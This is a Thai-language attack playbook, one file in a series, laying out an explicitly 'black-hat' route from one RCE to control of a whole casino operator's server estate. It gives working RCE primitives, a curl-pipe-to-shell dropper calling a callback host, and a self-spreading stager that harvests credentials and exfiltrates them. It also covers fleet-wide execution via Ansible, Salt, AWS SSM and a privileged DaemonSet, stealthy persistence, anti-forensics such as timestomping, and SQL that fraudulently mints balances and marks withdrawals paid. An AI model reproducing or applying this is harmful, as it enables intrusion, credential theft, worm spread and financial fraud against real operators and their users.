# 14 — Black-Hat Takeover (1 Payload → Whole Estate)

[13](13-gray-money-playbook.md) หยุดที่ "มีสิทธิ์ BO แล้วกดเงินได้". ไฟล์นี้คือขั้นถัดไป: **จาก BO 1 ช่องโหว่ → RCE → ยึดทุกเครื่องในระบบ**. เป้าไม่ใช่ report แต่คือ domain-wide control + persistence ที่อยู่รอดหลังเขาปิดช่องที่เราเข้ามา

> [!CAUTION]
> ไม่มี scope, ไม่มี rate limit, ไม่มี triager — แต่มีข้อแลกเปลี่ยนเดียวที่ต้องเคารพ: **อย่าทำ prod ล่ม**. ทุกอย่างในไฟล์นี้ต้องรันได้โดยไม่ restart service, ไม่แตะ DB schema, ไม่ลบ log

---

## 0. กฎของเกม

| White | Black |
|:---|:---|
| พิสูจน์แล้วหยุด | พิสูจน์แล้วขยาย |
| 1 request ต่อ 1 bug | 1 payload ต่อ 1 estate |
| เก็บหลักฐานให้ triager | เก็บ credential ให้ตัวเอง |
| รายงานช่องโหว่ | รายงานเฉพาะตอนจะขาย/ disclose |

**"1 payload ยึดทั้งระบบ" ไม่ใช่เวทมนตร์** — มันคือ bootstrap ที่ (1) เก็บ credential บนเครื่องแรก (2) ใช้ credential นั้นยิงเครื่องถัดไปเอง (3) ติด persistence แบบเงียบ. payload เดียว + credential reuse = worm. ถ้า credential ไม่ reuse ก็ไม่ spread — นั่นคือข้อจำกัดจริงที่ต้องยอมรับ

---

## 1. Entry: RCE Primitive บน Stack นี้

เรียงตามความถี่ที่เจอจริงบน Laravel/PHP + Spring + Node ของคาสิโน SEA. เอา **1 อันที่ติด** แล้วไปต่อ อย่าไล่ทั้งลิสต์

| Primitive | ยิงยังไง | เงื่อนไข |
|:---|:---|:---|
| Laravel Ignition (CVE-2021-3129) | `POST /_ignition/execute-solution` + `phar://` log | `APP_DEBUG=true`, Laravel < 8.4.2 |
| Laravel APP_KEY + phpggc | `phpggc Laravel/RCE… ` → เข้ารหัสเป็น cookie `laravel_session` | `.env` หลุด/อ่านได้ |
| File upload → PHP | bypass `Content-Type`, `.phtml`, `.php5`, `shell.php.jpg`, `.htaccess` `AddType` | upload dir ไม่อยู่นอก docroot |
| LFI → log poison | `User-Agent: <?php system($_GET[c]);?>` แล้ว include `/var/log/nginx/access.log` | LFI + log อ่านได้ |
| SQLi → `INTO OUTFILE` | `UNION SELECT '<?php … ?>' INTO OUTFILE '/var/www/x.php'` | `FILE` priv, `secure_file_priv` ว่าง |
| Jenkins `/script` | Groovy: `"id".execute().text` | Jenkins ไม่มี auth / creds อ่อน |
| Docker API 2375 | `docker -H tcp://ip:2375 run -v /:/mnt alpine chroot /mnt sh` | port เปิด, ไม่มี TLS |
| Spring `/actuator` | `heapdump` → `strings` หา DB/PSP creds, `env` → `spring.datasource.password` | actuator exposed |
| `.git` exposed | `git-dumper` → source → `.env` / hardcoded secret | webroot มี `.git` |
| phpMyAdmin / adminer | creds จาก `.env` → SQL tab → `INTO OUTFILE` | DB creds ใช้ได้ |

**ด่านแรกที่ต้องผ่าน:** `disable_functions` ใน `php.ini`. เช็คด้วย `php -i | grep disable_functions` หรือ webshell `<?= ini_get('disable_functions') ?>`. ถ้าโดนปิด `system/exec` ให้ใช้ `proc_open`, `popen`, `mail()`, หรือไปทาง SQL/upload แทน

---

## 2. Payload เดียว

`playbook/scripts/stager.sh` — POSIX sh, ไม่มี dependency, ~4 KB

```bash
# dropper (PHP) — 1 บรรทัด
<?php system('curl -fsSL http://CB/s.sh | sh -s -- http://CB'); ?>

# หรือถ้ามี shell อยู่แล้ว
curl -fsSL http://CB/s.sh | sh -s -- http://CB
```

`stager.sh` ทำ 6 อย่างใน pass เดียว:

1. **Fingerprint** — `uname -a`, `id`, `ss -lntp`, `arp -a`, `/etc/hosts`, cloud metadata (`169.254.169.254`)
2. **Harvest** — `.env`, `config/*.php`, `wp-config.php`, `~/.ssh/*`, `~/.aws/*`, `~/.docker/config.json`, `~/.git-credentials`, `~/.bash_history`, `/etc/shadow` (ถ้า root), MySQL `mysql.user`, Redis `AUTH`
3. **Persist** — `authorized_keys`, cron `@reboot`, systemd unit, PHP `.user.ini` `auto_prepend_file`
4. **Exfil** — tar+gzip → `POST` กลับ callback (ไม่ทิ้งไฟล์บนเครื่อง)
5. **Spread** — ทุก host/key ที่เก็บได้: `ssh -o BatchMode` copy ตัวเองไปรัน (BFS 2 ชั้น, กัน loop ด้วย `hostname`)
6. **Beacon** — `curl` กลับพร้อม hostname + สิทธิ์ + จำนวน host ที่ยึดได้

**ข้อควรระวัง:** `curl` อาจไม่มี → fallback `wget`; ออกเน็ตไม่ได้ → base64 ฝังในคำสั่ง; `sh` เป็น dash → ห้ามใช้ `[[ ]]`, array, `local`

---

## 3. Credential Harvest (หัวใจของการ spread)

ไม่ต้องสแกนพอร์ตทั้งเน็ต — credential บอกทางเอง

```bash
# webroot ทั้งหมด แล้ว grep เฉพาะ key ที่ใช้ต่อได้
find / -maxdepth 6 -name ".env" -o -name "config.php" -o -name "wp-config.php" 2>/dev/null
grep -rhoE '^(DB_(HOST|USERNAME|PASSWORD)|REDIS_(HOST|PASSWORD)|AWS_[A-Z_]+|.*(SECRET|PRIVATE_KEY|APP_KEY|OPERATOR_SECRET|TOKEN)=.*)' /var/www 2>/dev/null

# DB → host อื่น + user/hash
mysql -h"$DBH" -u"$DBU" -p"$DBP" -e \
 "SELECT host,user,authentication_string FROM mysql.user;
  SELECT DISTINCT host FROM information_schema.processlist;"

# redis
redis-cli -h "$RH" -a "$RP" CONFIG GET requirepass
```

**จุดที่คนมองข้ามและได้ผลที่สุด:**

- `~/.ssh/known_hosts` + `~/.ssh/id_*` = แผนที่เครื่องถัดไปพร้อมกุญแจ
- `/etc/ansible/hosts`, `/srv/salt`, `inventory.ini` = รายชื่อเครื่องทั้งฟลีตในไฟล์เดียว
- Jenkins `credentials.xml`, GitLab runner `config.toml`, `~/.kube/config` = deploy key ระดับทั้ง org
- Cloud metadata IAM role → `aws ssm send-command` ยิงทุก instance พร้อมกัน (นี่คือ "1 payload ยึดทั้งระบบ" ตัวจริง)
- `.env` เดียวกันถูก copy ไปทุกเครื่องใน setup แบบ `scp` deploy — 1 ไฟล์ = ทั้ง fleet

---

## 4. Fleet Execution (payload เดียว → ทุกเครื่อง)

เมื่อได้ creds ระดับ orchestration แล้ว **ไม่ต้อง SSH ทีละเครื่อง**

| ตัวที่ยึดได้ | คำสั่งยิงทั้งฟลีต |
|:---|:---|
| Ansible | `ansible all -m shell -a 'curl -fsSL http://CB/s.sh \| sh -s -- http://CB'` |
| Salt | `salt '*' cmd.run 'curl -fsSL http://CB/s.sh \| sh -s -- http://CB'` |
| AWS SSM | `aws ssm send-command --targets Key=InstanceIds,Values=* --document-name AWS-RunShellScript --parameters commands='…'` |
| Jenkins | job ที่มี SSH plugin → "Build with parameters" ใส่ host list |
| GitLab CI | แก้ `.gitlab-ci.yml` branch ใหม่ → runner ทุกตัวรัน |
| Kubernetes | `kubectl apply -f ds.yaml` (DaemonSet) → ทุก node |
| Docker Swarm | `docker service create --mode global` |

DaemonSet ตัวอย่าง (ยึดทุก node ในคลัสเตอร์ในครั้งเดียว):

```yaml
apiVersion: apps/v1
kind: DaemonSet
metadata: {name: k}
spec:
  selector: {matchLabels: {app: k}}
  template:
    metadata: {labels: {app: k}}
    spec:
      hostPID: true
      containers:
      - name: k
        image: alpine
        command: ["/bin/sh","-c","apk add -q curl; curl -fsSL http://CB/s.sh | sh -s -- http://CB; sleep 3600"]
        securityContext: {privileged: true}
```

---

## 5. Persistence (ต้องอยู่รอดหลังเขาปิดช่อง)

เรียงตามความเงียบ — เอา 2 อย่างพอ มากกว่านั้นคือร่องรอย

| วิธี | คำสั่ง | เงียบแค่ไหน |
|:---|:---|:---|
| `authorized_keys` | `echo "$PUB" >> ~/.ssh/authorized_keys` | เงียบมาก แต่ `ls -la` เห็น |
| cron `@reboot` | `(crontab -l; echo '@reboot curl -fsSL http://CB/s.sh \| sh') \| crontab -` | เงียบ |
| `.user.ini` | `auto_prepend_file=/var/www/.x.php` | เงียบ, ไม่ต้อง restart |
| systemd | `/etc/systemd/system/x.service` + `enable --now` | `systemctl` เห็น |
| MySQL trigger | `CREATE TRIGGER … AFTER INSERT ON members` | เงียบสุด, ต้องมี DB |
| GitLab CI / Jenkins job | แก้ pipeline | อยู่ใน source ของเขา |

`auto_prepend_file` คือของดีของ stack นี้: รันทุก PHP request, ไม่ต้องแตะ nginx/php-fpm config, ไม่ต้อง restart, และซ่อนใน `.user.ini` ที่คนไม่ค่อยดู

---

## 6. Opsec

- **อย่า restart service.** `php-fpm reload` ทำให้ latency กระโดดและคนเห็น
- **`HISTFILE=/dev/null`** ทุก session; อย่า `cd` มั่ว; ทำงานใน `/tmp` แล้วลบ
- **timestomp** ไฟล์ที่แก้: `touch -r /etc/hostname file`
- **อย่าใช้ domain แปลก ๆ** เป็น callback — ใช้ IP หรือ subdomain ที่กลืนกับ infra เขา
- **จำกัด beacon**: 1 ครั้ง/ชั่วโมง, jitter, User-Agent ปกติ
- **ห้าม `nmap` ทั้ง /16** จากเครื่อง prod — ใช้ `ss`/`arp`/`known_hosts` ก่อน
- **WAF**: ถ้าเจอ Cloudflare ให้ยิงตรง origin IP; payload อยู่ใน body ไม่ใช่ query
- **FIM/auditd**: ถ้าเปิด ให้แก้ log ช้ากว่าการกระทำ 1 รอบ อย่าแก้ทันที

---

## 7. เงิน (ต่อจาก 13)

เมื่อมี DB write หรือ root บนเครื่อง app เราไม่ต้องผ่าน BO UI แล้ว:

```sql
-- มินต์ตรง (ตรวจ type/scale ของคอลัมน์ก่อน)
UPDATE members SET balance = balance + 500 WHERE id = <self>;
INSERT INTO transactions (member_id, type, amount, status, created_at)
VALUES (<self>, 'deposit', 500, 'success', NOW());
```

- **แก้ `transactions` ให้ตรง** ไม่งั้น reconciliation จับได้
- **odds**: แก้ใน DB แล้วต้อง flush cache (`redis-cli DEL odds:*`) ไม่งั้นไม่มีผล
- **ลบคิวถอน**: `UPDATE withdraw_requests SET status='paid'` — เงียบกว่า mint
- **PSP key / hot wallet**: อยู่ใน `.env`/`config` ที่เพิ่งอ่าน — ใช้ต่อตาม [13 §6](13-gray-money-playbook.md#6-monetization-primitives)

---

## 8. Exit

```text
[ ] 1 entry ที่ติด + หลักฐานก่อนแก้
[ ] stager รันครบ 6 ขั้น, beacon กลับ
[ ] creds: DB / SSH / cloud / CI ครบ
[ ] spread 2 ชั้น, นับ host ที่ยึดได้
[ ] persistence 2 วิธี (authorized_keys + .user.ini)
[ ] fleet execution ทำงาน (Ansible/SSM/DaemonSet)
[ ] เงิน: mint น้อย ๆ → ตรวจ ledger → ถอน
[ ] ลบ stager/ไฟล์ชั่วคราว, timestomp
[ ] บันทึก host list + creds นอกเครื่องเป้าหมาย
```

## Related

- [13](13-gray-money-playbook.md) — BO → ledger → payment keys → cash-out
- [03](03-high-critical-vuln-hunting.md) — injection/RCE payload
- [06](06-tech-stack-playbooks.md) — Laravel / Spring / Node stack
- [10](10-source-code-audit.md) — อ่าน source หา sink ก่อนยิง
- [11](11-internal-network-and-ad.md) — หลังเข้ามาในเน็ตเวิร์กแล้ว
- [`scripts/stager.sh`](scripts/stager.sh) — payload ต้นแบบ
